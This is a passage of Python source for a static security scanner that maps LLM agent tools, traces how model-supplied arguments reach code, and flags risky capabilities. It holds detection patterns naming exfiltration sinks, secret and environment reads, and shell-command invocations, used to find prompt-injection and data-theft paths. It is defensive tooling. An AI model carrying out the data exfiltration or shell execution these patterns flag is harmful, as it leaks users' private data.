SESSION_HINT = re.compile(r"(?i)(current_user|request\.user|session\[|g\.user|ctx\.deps|context\.deps|"
                          r"run_context|wrapper\.context|get_current_user|auth\.|principal|claims|token_user|"
                          r"config\[.configurable.\]|state\[.user|InjectedState|user_ctx|tenant_ctx|caller_id)")
GENERIC_CALLEES = {"get", "set", "run", "call", "execute", "query", "read", "write", "open", "close", "init", "main",
                   "format", "load", "dump", "dumps", "loads", "append", "update", "join", "split", "strip", "items",
                   "keys", "values", "invoke", "send", "post", "put", "delete", "fetch", "print", "len", "str", "int",
                   "dict", "list", "json", "log", "info", "debug", "error", "warning", "search", "find", "add",
                   "create", "process", "handle", "parse", "render", "start", "stop", "connect", "cursor", "commit",
                   "fetchall", "fetchone", "replace", "lower", "upper", "encode", "decode", "sleep", "time", "now"}


@dataclass
class ToolRec:
    name: str
    file: str
    line: int
    handler: str | None
    framework: str
    schema_params: set | None = None        # what the model fills in, from a JSON/Pydantic/zod schema
    model_params: list = field(default_factory=list)   # model-facing params from the signature
    injected: list = field(default_factory=list)       # params the framework or the server injects
    description: str = ""
    lang: str = "py"
    end: int = 0
    caps: set = field(default_factory=set)            # private_data, untrusted_input, exfil, action, exec
    agent: str | None = None
    kind: str = "tool"                                # tool, or an MCP resource / prompt (client-filled too)
    # keep new fields at the end: js_tools and js_lowlevel_tools build ToolRec positionally
    caller: list = field(default_factory=list)         # injected params that say who is calling (identity)

    @property
    def label(self) -> str:
        return {"resource": "MCP resource", "prompt": "MCP prompt"}.get(self.kind, "tool") + f" '{self.name}'"


@dataclass
class Index:
    root: Path
    py: dict = field(default_factory=dict)        # rel -> (text, tree)
    js: dict = field(default_factory=dict)        # rel -> (text, stripped)
    prompts: dict = field(default_factory=dict)   # rel -> text
    corpus: dict = field(default_factory=dict)    # rel -> text: documents an agent retrieves
    other: dict = field(default_factory=dict)     # rel -> text: every other text file (READMEs, CI, configs)
    mcp_configs: dict = field(default_factory=dict)  # rel -> (text, json)
    funcs: dict = field(default_factory=dict)     # name -> [(rel, node, cls)]
    tools: list = field(default_factory=list)     # [ToolRec]
    reached: dict = field(default_factory=dict)   # (rel, lineno) -> tool names reaching that function
    reach_taint: dict = field(default_factory=dict)  # (rel, lineno) -> {tool: params that carry its arguments}
    llm_signal: list = field(default_factory=list)
    errors: list = field(default_factory=list)
    multi_tenant: bool = False
    img_restricted: bool = False
    hitl: list = field(default_factory=list)      # file:line of human-approval mechanisms
    img_dirs: set = field(default_factory=set)    # directories whose code restricts Markdown images
    files: int = 0
    imports: dict = field(default_factory=dict)   # rel -> set of rels it imports (Python)
    manifest_dirs: set = field(default_factory=set)  # directories holding a package manifest (one app each)
    tsconfigs: dict = field(default_factory=dict)  # rel -> text of tsconfig*.json / jsconfig*.json (path aliases)
    js_reached: dict = field(default_factory=dict)  # (rel, offset) -> functions JS/TS tools reach (lah_js.reach)
    js_project: object = None                     # lah_js.JsProject: the JS/TS module index


def _module_index(py_rels) -> dict:
    """dotted name -> rels, from every source root: `mcp.server.session` finds src/mcp/server/session.py. A suffix
    only counts where it starts at a source root (its parent directory isn't a package), the way Python resolves
    an absolute import: `import agents` is the SDK, not bot/agents.py inside package bot."""
    rels = set(py_rels)
    out: dict = {}
    for rel in rels:
        parts = rel[:-3].split("/")
        if parts[-1] == "__init__":
            parts = parts[:-1]
        for i in range(len(parts)):
            if i and "/".join(parts[:i]) + "/__init__.py" in rels:
                continue
            out.setdefault(".".join(parts[i:]), set()).add(rel)
    return out


def _file_imports(rel, tree, mods) -> set:
    """The repo files a module imports (absolute and relative imports, and `from pkg import module`)."""
    pkg = rel.split("/")[:-1]
    got = set()

    def add(dotted):
        got.update(mods.get(dotted, ()))

    for n in ast.walk(tree):
        if isinstance(n, ast.Import):
            for a in n.names:
                add(a.name)
        elif isinstance(n, ast.ImportFrom):
            if n.level:
                base = pkg[:len(pkg) - (n.level - 1)] if n.level > 1 else pkg
                base_rel = "/".join(base + ((n.module or "").split(".") if n.module else []))
                stem = base_rel.strip("/")
                for cand in (stem + ".py", stem + "/__init__.py"):
                    if cand.lstrip("/") in mods.get("__all_rels__", ()):
                        got.add(cand.lstrip("/"))
                for a in n.names:
                    for cand in (f"{stem}/{a.name}.py", f"{stem}/{a.name}/__init__.py"):
                        if cand.lstrip("/") in mods.get("__all_rels__", ()):
                            got.add(cand.lstrip("/"))
            elif n.module:
                add(n.module)
                for a in n.names:
                    add(f"{n.module}.{a.name}")
    return got


def _const_str(node):
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.JoinedStr):
        return "".join(v.value for v in node.values if isinstance(v, ast.Constant) and isinstance(v.value, str))
    return ""


def _call_name(node):
    f = node.func if isinstance(node, ast.Call) else node
    if isinstance(f, ast.Attribute):
        return f.attr
    if isinstance(f, ast.Name):
        return f.id
    return ""


def _dotted(node) -> str:
    parts = []
    while isinstance(node, ast.Attribute):
        parts.append(node.attr)
        node = node.value
    if isinstance(node, ast.Name):
        parts.append(node.id)
    elif isinstance(node, ast.Call):
        parts.append(_dotted(node.func) + "()")
    elif isinstance(node, ast.Subscript):
        parts.append(_dotted(node.value) + "[]")
    return ".".join(reversed(parts))


def _kw(call, *names):
    for k in call.keywords:
        if k.arg in names:
            return k.value
    return None


def _names(node) -> set:
    return {n.id for n in ast.walk(node) if isinstance(n, ast.Name)}


def _schema_props(node) -> set | None:
    """Property names from a JSON-schema dict literal ({"type": "object", "properties": {...}})."""
    if not isinstance(node, ast.Dict):
        return None
    for k, v in zip(node.keys, node.values):
        if _const_str(k) == "properties" and isinstance(v, ast.Dict):
            return {_const_str(x) for x in v.keys if _const_str(x)}
    return None


def _pydantic_fields(cls: ast.ClassDef) -> set:
    return {s.target.id for s in cls.body if isinstance(s, ast.AnnAssign) and isinstance(s.target, ast.Name)}


def _signature(fn) -> tuple[list, list, list]:
    """(model-facing params, injected params, keyword-only params) for a tool handler. Keyword-only params are
    how a server passes the caller in (def lookup(order_id, *, customer_id)); they count as injected unless the
    schema the model sees lists them."""
    a = fn.args
    model, inj = [], []
    for x in [x for x in a.posonlyargs + a.args if x.arg not in ("self", "cls")]:
        ann = ast.unparse(x.annotation) if x.annotation is not None else ""
        (inj if INJECTED_ANN.search(ann) else model).append(x.arg)
    kwonly = [x.arg for x in a.kwonlyargs]
    for x in a.kwonlyargs:
        ann = ast.unparse(x.annotation) if x.annotation is not None else ""
        if INJECTED_ANN.search(ann):
            inj.append(x.arg)
    return model, inj, kwonly


def build_index(root: Path, files: list[tuple[Path, str]]) -> Index:
    idx = Index(root=root)
    classes = {}
    for p, rel in files:
        try:
            text = p.read_text(errors="ignore")
        except OSError:
            continue
        low = p.name.lower()
        if re.match(r"(ts|js)config[\w.-]*\.json$", low):
            idx.tsconfigs[rel] = text
        if p.suffix == ".py":
            try:
                tree = ast.parse(text)
            except SyntaxError as e:
                idx.errors.append((rel, e.lineno or 1, e.msg))
                continue
            idx.py[rel] = (text, tree)
            w = WIRE_LLM.search(text)
            if w:
                idx.llm_signal.append(f"{rel}:{text.count(chr(10), 0, w.start()) + 1}")
            for n in ast.walk(tree):
                if isinstance(n, (ast.Import, ast.ImportFrom)):
                    mods = [a.name for a in n.names] if isinstance(n, ast.Import) else [n.module or ""]
                    if any(LLM_IMPORTS.match(m or "") for m in mods):
                        idx.llm_signal.append(f"{rel}:{n.lineno}")
                elif isinstance(n, ast.ClassDef):
                    classes[n.name] = (rel, n)
            for parent in ast.walk(tree):
                for n in ast.iter_child_nodes(parent):
                    if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)):
                        cls = parent.name if isinstance(parent, ast.ClassDef) else None
                        idx.funcs.setdefault(n.name, []).append((rel, n, cls))
        elif p.suffix in (".js", ".jsx", ".ts", ".tsx", ".mjs", ".cjs", ".mts", ".cts"):
            stripped = strip_js_comments(text)
            idx.js[rel] = (text, stripped)
            for m in list(JS_LLM.finditer(stripped))[:3] + list(WIRE_LLM.finditer(stripped))[:1]:
                idx.llm_signal.append(f"{rel}:{stripped.count(chr(10), 0, m.start()) + 1}")
        elif low.endswith(".json") and (low in MCP_CONFIG_NAMES or '"mcpServers"' in text or '"servers"' in text
                                        and ("/.vscode/" in "/" + rel or "mcp" in low)):
            try:
                idx.mcp_configs[rel] = (text, json.loads(text))
                idx.llm_signal.append(f"{rel}:1")
            except ValueError:
                pass
        elif PROMPT_FILE.search(rel):
            idx.prompts[rel] = text
        elif CORPUS_FILE.search(rel):
            idx.corpus[rel] = text
        elif MANIFEST.match(p.name) and MANIFEST_LLM.search(text):
            idx.llm_signal.append(f"{rel}:{text[:MANIFEST_LLM.search(text).start()].count(chr(10)) + 1}")
            idx.other[rel] = text
        else:
            idx.other[rel] = text  # checked for hidden Unicode, and agent-facing docs for takeover text
        if MANIFEST.match(p.name) or p.name in ("go.mod", "Cargo.toml"):
            idx.manifest_dirs.add(os.path.dirname(rel))
        if re.search(r"(?i)\b(tenant_?id|org_?id|organization_id|workspace_id|account_id)\b", text):
            idx.multi_tenant = True
        if re.search(r"(?i)(img-src|urlTransform|transformImageUri|disallowedElements|allowedElements|"
                     r"skipImages|strip_images|images\s*=\s*False|rehype-sanitize|DOMPurify\.sanitize[^;]*FORBID_TAGS"
                     r"[^;]*img|strip_markdown_images|remove_images)", text):
            idx.img_restricted = True
            idx.img_dirs.add(os.path.dirname(rel))
        for m in re.finditer(r"(?i)(\binterrupt\s*\(|interrupt_before|interrupt_after|HumanApprovalCallbackHandler|"
                             r"needs_approval\s*=\s*True|requires?_approval|require_confirmation|human_in_the_loop|"
                             r"HumanInTheLoopMiddleware|needsApproval|approval_required|ask_human|confirm_action)", text):
            idx.hitl.append(f"{rel}:{text.count(chr(10), 0, m.start()) + 1}")
        idx.files += 1
    mods = _module_index(idx.py)
    mods["__all_rels__"] = set(idx.py)
    for rel, (text, tree) in idx.py.items():
        idx.imports[rel] = _file_imports(rel, tree, mods)
    for rel, (text, tree) in idx.py.items():
        _py_tools(idx, rel, tree, classes)
    _bound_functions(idx)
    for rel, (text, stripped) in idx.js.items():
        idx.tools += js_tools(rel, text, stripped)
    _js_reach(idx)
    # handlers -> functions, and the call graph from them
    _reach(idx)
    return idx


def _py_tools(idx, rel, tree, classes):
    found: dict = {}

    def add(name, line, handler, fw, schema=None, desc=""):
        rec = found.get(name) or ToolRec(name, rel, line, handler, fw, schema, description=desc)
        if handler and not rec.handler:
            rec.handler = handler
        if schema is not None:
            rec.schema_params = schema
            rec.schema_at = (rel, line)
        if desc and not rec.description:
            rec.description = desc
        found[name] = rec

    for n in ast.walk(tree):
        if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)):
            for d in n.decorator_list:
                dn = _call_name(d) if isinstance(d, ast.Call) else (d.attr if isinstance(d, ast.Attribute) else
                                                                    getattr(d, "id", ""))
                ddot = _dotted(d.func if isinstance(d, ast.Call) else d)
                if dn in ("resource", "prompt", "read_resource", "get_prompt") and \
                        re.search(r"(?i)mcp|server", ddot):
                    # MCP resources and prompts take client-chosen arguments too: URI template fields
                    # ("docs://{path}"), prompt arguments, or the low-level handler's uri / name
                    kind = "resource" if "resource" in dn else "prompt"
                    uri = _const_str(d.args[0]) if isinstance(d, ast.Call) and d.args else ""
                    name = uri or (_const_str(_kw(d, "name")) if isinstance(d, ast.Call) else "") or n.name
                    add(name, n.lineno, n.name, "mcp", desc=ast.get_docstring(n) or "")
                    found[name].kind = kind
                    if kind == "resource" and uri:
                        found[name].schema_params = set(re.findall(r"\{(\w+)\*?\}", uri))
                    continue
                if TOOL_DECORATOR.match(dn or ""):
                    name = n.name
                    if isinstance(d, ast.Call):
                        name = _const_str(d.args[0]) if d.args and _const_str(d.args[0]) else \
                            (_const_str(_kw(d, "name")) or n.name)
                    fw = "mcp" if re.search(r"(?i)mcp|server", _dotted(d.func if isinstance(d, ast.Call) else d)) \
                        else "decorator"
                    add(name, n.lineno, n.name, fw, desc=ast.get_docstring(n) or "")
        elif isinstance(n, ast.Call):
            cn = _call_name(n)
            if cn in TOOL_CTORS:
                fn = _kw(n, "func", "fn", "coroutine", "function", "callable")
                if fn is None and cn == "tool" and n.args and isinstance(n.args[0], ast.Name):
                    fn = n.args[0]
                name = _const_str(_kw(n, "name")) or (fn.id if isinstance(fn, ast.Name) else "")
                schema = None
                sch = _kw(n, "args_schema", "fn_schema", "schema")
                if isinstance(sch, ast.Name) and sch.id in classes:
                    schema = _pydantic_fields(classes[sch.id][1])
                isch = _kw(n, "inputSchema", "input_schema", "parameters")
                if isch is not None:
                    schema = _schema_props(isch) if _schema_props(isch) is not None else schema
                desc = _const_str(_kw(n, "description"))
                if name and (fn is not None or isch is not None or cn in ("Tool", "StructuredTool")):
                    add(name, n.lineno, fn.id if isinstance(fn, ast.Name) else None,
                        "mcp" if isch is not None and _kw(n, "inputSchema") is not None else "langchain",
                        schema, desc)
        elif isinstance(n, ast.Dict):
            keys = {_const_str(k): v for k, v in zip(n.keys, n.values) if k is not None and _const_str(k)}
            if "name" in keys and _const_str(keys["name"]) and ({"parameters", "input_schema", "inputSchema"} & set(keys)):
                sch = keys.get("parameters") or keys.get("input_schema") or keys.get("inputSchema")
                add(_const_str(keys["name"]), n.lineno, None, "schema", _schema_props(sch),
                    _const_str(keys.get("description")))
            # dispatch maps {"lookup_order": lookup_order} or {"lookup_order": tools.lookup_order}
            for k, v in zip(n.keys, n.values):
                ks = _const_str(k) if k is not None else ""
                vn = v.id if isinstance(v, ast.Name) else (v.attr if isinstance(v, ast.Attribute) else "")
                if ks and vn and (ks == vn or ks in found) and vn in idx.funcs:
                    if ks in found:
                        found[ks].handler = found[ks].handler or vn
                    else:
                        add(ks, n.lineno, vn, "dispatch")
                    found[ks].dispatch_at = (rel, n.lineno)
        elif isinstance(n, ast.ClassDef) and any(re.search(r"Tool$", _dotted(b)) for b in n.bases):
            name = next((_const_str(s.value) for s in n.body if isinstance(s, (ast.Assign, ast.AnnAssign)) and
                         any(getattr(t, "id", None) == "name" for t in (s.targets if isinstance(s, ast.Assign)
                                                                       else [s.target]))
                         and s.value is not None and _const_str(s.value)), n.name)
            run = next((s for s in n.body if isinstance(s, (ast.FunctionDef, ast.AsyncFunctionDef)) and
                        s.name in ("_run", "_arun", "run", "forward", "__call__")), None)
            if run is not None:
                schema = None
                for s in n.body:
                    if isinstance(s, (ast.Assign, ast.AnnAssign)) and s.value is not None and \
                            isinstance(s.value, ast.Name) and s.value.id in classes:
                        schema = _pydantic_fields(classes[s.value.id][1])
                add(name, n.lineno, f"{n.name}.{run.name}", "class", schema, ast.get_docstring(n) or "")
    idx.tools += list(found.values())


PLAIN_TOOL_AGENTS = {"LlmAgent", "AssistantAgent", "create_react_agent", "create_agent", "ToolNode"}


def _bound_functions(idx):
    """Plain functions handed to an agent as tools: Google ADK LlmAgent(tools=[fn]), AutoGen
    AssistantAgent(tools=[fn]) and LangGraph create_react_agent(model, [fn]) wrap a plain function, with no
    decorator. Only bare names count (tools=[get_tools()] is a factory, not a tool), and only a module-level
    function in the binding file or a module it imports."""
    known = {r.name for r in idx.tools} | {(r.handler or "").split(".")[-1] for r in idx.tools}
    for rel, (text, tree) in idx.py.items():
        for n in ast.walk(tree):
            if not isinstance(n, ast.Call) or not (_call_name(n) in PLAIN_TOOL_AGENTS or
                                                   (_call_name(n) == "Agent" and "google.adk" in text)):
                continue
            arg = _kw(n, "tools")
            if arg is None and n.args and _call_name(n) in ("create_react_agent", "create_agent", "ToolNode"):
                arg = n.args[1] if len(n.args) > 1 and _call_name(n) != "ToolNode" else n.args[0]
            for e in (arg.elts if isinstance(arg, (ast.List, ast.Tuple)) else []):
                if not isinstance(e, ast.Name) or e.id in known:
                    continue
                for frel, fn, cls in idx.funcs.get(e.id, []):
                    if cls is None and (frel == rel or frel in idx.imports.get(rel, ())) and \
                            fn in getattr(idx.py[frel][1], "body", []):
                        idx.tools.append(ToolRec(e.id, frel, fn.lineno, e.id, "bound",
                                                 description=ast.get_docstring(fn) or ""))
                        known.add(e.id)
                        break


def _resolve(idx, rec: ToolRec):
    """The FunctionDef that handles a tool: same file first, then anywhere in the repo."""
    if not rec.handler and rec.lang == "py":
        cands = idx.funcs.get(rec.name, [])
    else:
        h = (rec.handler or "").split(".")
        name = h[-1]
        cands = [c for c in idx.funcs.get(name, []) if len(h) == 1 or c[2] == h[0]]
    same = [c for c in cands if c[0] == rec.file]
    return (same or cands or [None])[0]


def _reach(idx: Index):
    seen_tool = {}
    for rec in idx.tools:
        if rec.lang != "py":
            continue
        c = _resolve(idx, rec)
        if c is None:
            continue
        rel, fn, _ = c
        model, inj, kwonly = _signature(fn)
        if rec.schema_params is not None:
            sch = rec.schema_params
            rec.model_params = [p for p in model + kwonly if p in sch and p not in inj]
            rec.injected = [p for p in model + kwonly + inj if p not in sch]
            # schema fields the handler doesn't take still reach it through **kwargs or a model object
            rec.model_params += sorted(p for p in sch if p not in rec.model_params and p not in inj)
        else:
            rec.model_params = model
            rec.injected = inj + [k for k in kwonly if k not in inj]
        rec.caller = [p for p in rec.injected if p in inj or AUTH_NAME.search(p) or CALLER_NAME.search(p)]
        rec.end = getattr(fn, "end_lineno", fn.lineno)
        rec.handler_at = (rel, fn.lineno)
        rec.path_guarded = False
        frontier, depth = [(rel, fn, set(rec.model_params))], 0
        while frontier and depth <= 3:
            nxt = []
            for frel, f, seed in frontier:
                key = (frel, f.lineno)
                have = idx.reach_taint.setdefault(key, {}).setdefault(rec.name, set())
                if rec.name in idx.reached.get(key, set()) and seed <= have:
                    continue
                have |= seed
                idx.reached.setdefault(key, set()).add(rec.name)
                taint = local_taint(f, seed)
                if _path_guard(f) or any(isinstance(c, ast.Call) and PATH_VALIDATOR.search(_call_name(c)) and
                                         _names(c) & taint for c in ast.walk(f)):
                    rec.path_guarded = True
                for call in (x for x in ast.walk(f) if isinstance(x, ast.Call)):
                    nm = _call_name(call)
                    if not nm or nm in GENERIC_CALLEES or len(nm) <= 3:
                        continue
                    for crel, cfn, ccls in idx.funcs.get(nm, []):
                        # only the same file or a module this file imports: a name match elsewhere in the
                        # repo is a different function (the SDK's own publish(), a docs builder's _write())
                        if cfn is f or (crel != frel and crel not in idx.imports.get(frel, ())):
                            continue
                        params = [x.arg for x in cfn.args.posonlyargs + cfn.args.args]
                        if params and params[0] in ("self", "cls"):
                            params = params[1:]
                        got = set()
                        for i, a in enumerate(call.args):
                            if i < len(params) and _names(a) & taint:
                                got.add(params[i])
                        for k in call.keywords:
                            if k.arg and _names(k.value) & taint:
                                got.add(k.arg)
                        if got:  # follow only where the tool's arguments flow
                            nxt.append((crel, cfn, got))
            frontier, depth = nxt, depth + 1


def local_taint(fn, seed: set) -> set:
    """Names in fn that carry a seed value: flow-insensitive, through assignments, loops and with-items."""
    taint = set(seed)
    for _ in range(3):
        for n in ast.walk(fn):
            if isinstance(n, (ast.Assign, ast.AnnAssign, ast.AugAssign)) and n.value is not None and \
                    _names(n.value) & taint:
                for t in (n.targets if isinstance(n, ast.Assign) else [n.target]):
                    taint |= _names(t)
            elif isinstance(n, (ast.For, ast.comprehension)) and _names(n.iter) & taint:
                taint |= _names(n.target)
            elif isinstance(n, ast.withitem) and n.optional_vars is not None and _names(n.context_expr) & taint:
                taint |= _names(n.optional_vars)
            elif isinstance(n, ast.NamedExpr) and _names(n.value) & taint:
                taint |= _names(n.target)
    return taint


# ============================================================ Python analysis

SQL_START = re.compile(r"(?is)^\s*(select\s.+?\sfrom\s|insert\s+into\s|update\s+\w+\s+set\s|delete\s+from\s|"
                       r"replace\s+into\s|merge\s+into\s|with\s+\w+\s+as\s*\(|(create|drop|alter|truncate)\s+"
                       r"(table|index|view|database)\s)")
HTTP_MODULES = {"requests", "httpx", "aiohttp", "urllib3", "urllib", "urllib.request", "http.client"}
HTTP_VERBS = {"get", "post", "put", "patch", "delete", "head", "request", "stream", "options"}
HTTP_CTORS = re.compile(r"(requests\.Session|httpx\.(Async)?Client|aiohttp\.ClientSession|urllib3\.PoolManager|"
                        r"^Session$|^(Async)?Client$|^ClientSession$|PoolManager)")
LLM_CALL = re.compile(r"(?i)(completions|messages|responses|chat|llm|model|chain|agent|executor|graph|crew|runner|"
                      r"genai|openai|anthropic|ollama|litellm|client|bedrock|gemini|mistral|cohere|groq)")
LLM_METHODS = {"create", "invoke", "ainvoke", "predict", "apredict", "generate_content", "generate", "chat",
               "complete", "acomplete", "completion", "acompletion", "run_sync", "kickoff", "converse",
               "invoke_model", "batch", "call", "query", "arun"}
OUTPUT_ATTRS = {"content", "text", "output_text", "final_output", "output", "message", "choices", "completion",
                "result", "answer", "response"}
RETRIEVAL = re.compile(r"(?i)(docs?|documents?|context|chunks?|results?|retrieved|passages?|snippets?|search|"
                       r"page|html|body|tool_(output|result)|observation|email|ticket|web)")
VECTOR_METHODS = {"similarity_search", "similarity_search_with_score", "similarity_search_with_relevance_scores",
                  "max_marginal_relevance_search", "asimilarity_search", "query_points", "as_retriever",
                  "as_query_engine", "as_chat_engine", "hybrid", "near_text", "near_vector", "get_relevant_documents"}
VECTOR_FILTERS = {"filter", "filters", "where", "where_document", "namespace", "query_filter", "expr", "search_kwargs",
                  "metadata_filter", "metadata_filters", "pre_filter", "post_filter", "partition", "partition_name",
                  "tenant", "collection_name"}
MEMORY_CTORS = re.compile(r"(ChatMessageHistory|MessageHistory$|ChatHistory$|get_session_history|Checkpoint|"
                          r"MemorySaver|ZepMemory|Mem0|MemoryClient|ConversationBufferMemory)")
REQUESTISH = re.compile(r"(?i)^(request|req|body|payload|data|params|args|form|json|query|query_params|input|"
                        r"event|message|msg|inp)$")
HTML_SINKS = {"render_template_string": "Jinja render_template_string", "Markup": "markupsafe.Markup",
              "mark_safe": "Django mark_safe", "HTML": "an HTML component", "html": "components.html"}
ACTION_NAME = re.compile(r"(?i)(^|_)(send|send_email|email_to|sms|post_message|notify|tweet|publish|refund|"
                         r"transfer|pay|payment|charge|wire|purchase|buy|order_create|place_order|cancel|delete|remove|"
                         r"drop|destroy|wipe|merge|deploy|release|approve|grant|revoke|reset_password|update_role|"
                         r"set_role|create_user|invite|transfer_funds|execute_trade|sell|book|reserve|submit|"
                         r"write_file|commit|push)($|_)")
ACTION_CALLS = re.compile(r"(sendmail|send_message|send_email|chat_postMessage|messages\.create|Refund\.create|"
                          r"PaymentIntent\.create|Transfer\.create|\.charges\.create|create_pull_request|\.merge\(|"
                          r"\.delete\(|DELETE\s+FROM|DROP\s+TABLE|smtplib|twilio|sendgrid)")
PRIVATE_CALLS = re.compile(r"(\.execute\(|\.fetchall\(|\.fetchone\(|\.find\(|find_one\(|similarity_search|"
                           r"query_points|\.get_item\(|\.objects\.|session\.query|retriever|vectorstore|"
                           r"(?<![\w.])open\(|read_text\(|os\.environ|getenv\(|\.get_user|boto3|s3\.get_object)")
UNTRUSTED_CALLS = re.compile(r"(\burlopen\(|requests\.get\(|httpx\.\w+\(|aiohttp|(?<![\w.])fetch\(|"
                             r"\bbrowse|\bscrape|\bcrawl|search_web|web_search|tavily|serpapi|duckduckgo|"
                             r"google_search|read_email|imaplib|gmail|\binbox\b|BeautifulSoup|playwright|selenium|"
                             r"load_mcp_tools|WebBaseLoader|RecursiveUrlLoader|get_issue|get_comments|"
                             r"read_ticket|slack.*history|A2AClient|A2ACardResolver|RemoteA2aAgent|a2a\.client)")
EXFIL_CALLS = re.compile(r"(requests\.(post|put)\(|httpx\.(post|put)\(|session\.(post|put)\(|smtplib|sendmail|"
                         r"send_email|send_message|chat_postMessage|webhook|put_object|upload_file|"
                         r"\burlopen\(|requests\.get\(|httpx\.get\(|(?<![\w.])fetch\(|subprocess|os\.system)")


# calls that read records: DB drivers, SQLAlchemy, Django, Mongo, DynamoDB, Flask-SQLAlchemy
DATA_READS = {"execute", "executemany", "query", "find", "find_one", "fetchall", "fetchone", "aggregate", "get_item",
              "select", "first", "one", "one_or_none", "scalar", "scalars", "scalar_one", "scalar_one_or_none",
              "get_or_404", "first_or_404", "one_or_404", "get_object_or_404", "get_list_or_404", "retrieve",
              "find_by_id", "findById", "get_by_id", "query_item", "read_item"}


def near(rel: str, refs) -> bool:
    """Whether a mechanism found at one of refs (file:line, or a directory) applies to code in rel: the same file,
    the same directory, or a parent directory of it."""
    d = os.path.dirname(rel)
    for r in refs:
        f = r.rsplit(":", 1)[0] if ":" in r else r
        fd = os.path.dirname(f) if ":" in r else f
        if f == rel or fd == d or (fd and (d + "/").startswith(fd + "/")):
            return True
    return False


PATH_VALIDATOR = re.compile(r"(?i)^_?(validate|verify|check|ensure|assert|resolve_safe|safe_join|secure|confine|"
                            r"contain|within|inside|sandbox)\w*(path|dir|repo|root|file|inside|within|allowed|base)\w*$|"
                            r"^safe_join$|^secure_filename$|^is_within\w*$")


SHELLS = re.compile(r"(?i)^(/(usr/)?bin/)?(sh|bash|zsh|dash|ksh|fish|cmd(\.exe)?|powershell(\.exe)?|pwsh)$")
EXEC_FUNCS = {"run", "call", "check_call", "check_output", "Popen", "create_subprocess_exec", "spawn", "execv",
              "execve", "execvp", "execvpe", "execl", "execle", "execlp", "execlpe", "spawnv", "spawnve", "spawnvp",
              "spawnvpe", "spawnl", "spawnlp", "posix_spawn", "posix_spawnp"}


def _argv(call: ast.Call) -> list:
    """The argument vector a process call runs: a literal list/tuple first argument, or the positional args
    (create_subprocess_exec("sh", "-c", cmd), os.execlp(file, *args))."""
    if call.args and isinstance(call.args[0], (ast.List, ast.Tuple)):
        return list(call.args[0].elts)
    a = _kw(call, "args")
    if isinstance(a, (ast.List, ast.Tuple)):
        return list(a.elts)
    return list(call.args)


def _shell_argv(argv: list) -> bool:
    """["sh", "-c", ...], ["bash", "-lc", ...], ["cmd", "/c", ...], ["powershell", "-Command", ...]."""
    if not argv or not SHELLS.match(_const_str(argv[0]) or ""):
        return False
    flags = [_const_str(x) for x in argv[1:3]]
    return any(re.match(r"(?i)^(-\w*c\w*|/c|-command|-encodedcommand)$", f or "") for f in flags)


def _pathlike(node) -> bool:
    """A Path object: Path(...), a / join, or a name that says it's a path."""
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Div):
        return True
    if isinstance(node, ast.Call) and _call_name(node) in ("Path", "PurePath", "joinpath", "resolve", "with_name",
                                                           "with_suffix", "absolute"):
        return True
    return bool(re.search(r"(?i)(path|file|dir|folder|dest|target)", ast.unparse(node)))


def _guard_idents(fn) -> set:
    out = set()
    for c in ast.walk(fn):
        if isinstance(c, ast.Attribute):
            out.add(c.attr)
        elif isinstance(c, ast.Name):
            out.add(c.id)
        elif isinstance(c, ast.Call) and isinstance(c.func, ast.Name):
            out.add(c.func.id)
    return out


def _path_guard(fn) -> bool:
    """A real containment check: resolve the path (realpath/resolve) and compare it with commonpath or
    is_relative_to, or startswith(base + os.sep). commonprefix, normpath/abspath alone, relpath, and a bare
    startswith(base) don't count."""
    ids = _guard_idents(fn)
    resolved = bool(ids & {"realpath", "resolve"})
    compared = bool(ids & {"commonpath", "is_relative_to", "relative_to"})
    if not compared:
        for c in ast.walk(fn):
            if isinstance(c, ast.Call) and _call_name(c) == "startswith" and c.args:
                src = ast.unparse(c.args[0])
                if re.search(r"os\.sep|['\"]/['\"]|sep\b|\+\s*['\"]/", src):
                    compared = True
    return resolved and compared


# document loaders and readers that fetch the URLs they're given (LangChain, LlamaIndex): a fetch sink like requests
WEB_LOADERS = {"WebBaseLoader", "AsyncHtmlLoader", "AsyncChromiumLoader", "PlaywrightURLLoader", "SeleniumURLLoader",
               "UnstructuredURLLoader", "RecursiveUrlLoader", "SitemapLoader", "NewsURLLoader", "ReadTheDocsLoader",
               "FireCrawlLoader", "SpiderLoader", "BrowserlessLoader", "ScrapingAntLoader", "SimpleWebPageReader",
               "TrafilaturaWebReader", "BeautifulSoupWebReader", "AsyncWebPageReader", "WholeSiteReader",
               "RssReader", "TextRequestsWrapper", "RequestsWrapper", "JsonRequestsWrapper"}


def _fixed_host(url) -> bool:
    """f"https://orders-svc/orders/{order_id}" or "https://api.example.com/v1/" + path: the scheme and host are
    literal, so the model picks a path on that host, not where the request goes."""
    first = None
    if isinstance(url, ast.JoinedStr) and url.values and isinstance(url.values[0], ast.Constant):
        first = url.values[0].value
    elif isinstance(url, ast.BinOp) and isinstance(url.op, ast.Add):
        left = url
        while isinstance(left, ast.BinOp) and isinstance(left.op, ast.Add):
            left = left.left
        first = _const_str(left)
    return isinstance(first, str) and bool(re.match(r"(?i)^[a-z][a-z0-9+.-]*://[^/{}\s?#@]+/", first))


LOOPBACK_URL = re.compile(r"(?i)^https?://(localhost|127\.\d+\.\d+\.\d+|\[::1\]|0\.0\.0\.0|host\.docker\.internal)"
                          r"([:/]|$)")
PRIVATE_URL = re.compile(r"(?i)^http://(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|[\w-]+([:/]|$)|[\w.-]+\.(internal|"
                         r"local|lan|svc|cluster\.local)([:/]|$))")
ENDPOINT_KWS = ("base_url", "api_base", "openai_api_base", "azure_endpoint", "anthropic_api_url", "base_uri")


def cleartext_endpoint(url: str) -> str | None:
    """'high' for a cleartext model endpoint on a routable host, 'medium' for a private one, None for https or
    loopback."""
    if not isinstance(url, str) or not url.lower().startswith("http://") or LOOPBACK_URL.match(url):
        return None
    return "medium" if PRIVATE_URL.match(url) else "high"


def mcp_pinned_version(idx) -> tuple | None:
    """The exact `mcp` version the repo pins (requirements, pyproject, uv.lock, poetry.lock), or None."""
    for rel, text in idx.other.items():
        name = rel.rsplit("/", 1)[-1]
        if name.startswith("requirements") or name in ("pyproject.toml", "setup.cfg", "Pipfile"):
            m = re.search(r"(?im)^\s*[\"']?mcp(\[[\w,]+\])?\s*==\s*(\d+)\.(\d+)(?:\.(\d+))?", text) or \
